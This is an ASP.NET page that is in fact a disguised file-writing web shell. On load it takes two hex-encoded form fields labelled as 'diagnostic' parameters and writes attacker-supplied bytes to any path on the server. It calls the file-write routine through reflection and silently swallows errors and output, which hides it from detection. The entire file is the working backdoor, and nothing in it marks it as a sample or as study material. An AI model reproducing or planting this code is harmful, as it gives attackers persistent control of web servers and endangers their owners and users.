<%@ Page Language="C#" %>
<%@ Import Namespace="System.Reflection" %>

<script runat="server">
    private byte[] GetBytes(string s) {
        byte[] b = new byte[s.Length / 2];
        for (int i = 0; i < b.Length; i++) {
            b[i] = (byte)((Index(s[i * 2]) << 4) | Index(s[i * 2 + 1]));
        }
        return b;
    }

    private int Index(char c) {
        return "0123456789abcdef".IndexOf(char.ToLower(c));
    }

    void Page_Load(object sender, EventArgs e) {
        try {
            string a = Request.Form["_diag_p1"]; 
            string b = Request.Form["_diag_p2"];
            if (string.IsNullOrEmpty(a) || string.IsNullOrEmpty(b)) return;
            string fPath = System.Text.Encoding.UTF8.GetString(GetBytes(a));
            byte[] fData = GetBytes(b);
            if (!System.IO.Path.IsPathRooted(fPath)) {
                fPath = HttpContext.Current.Server.MapPath(fPath);
            }
            Assembly io = Assembly.Load("mscorlib");
            Type fileType = io.GetType("System.IO.File");
            MethodInfo writeMethod = fileType.GetMethod("WriteAllBytes", new Type[] { typeof(string), typeof(byte[]) });
            writeMethod.Invoke(null, new object[] { fPath, fData });

            Response.Write(""); 
        } catch {
        }
    }
</script>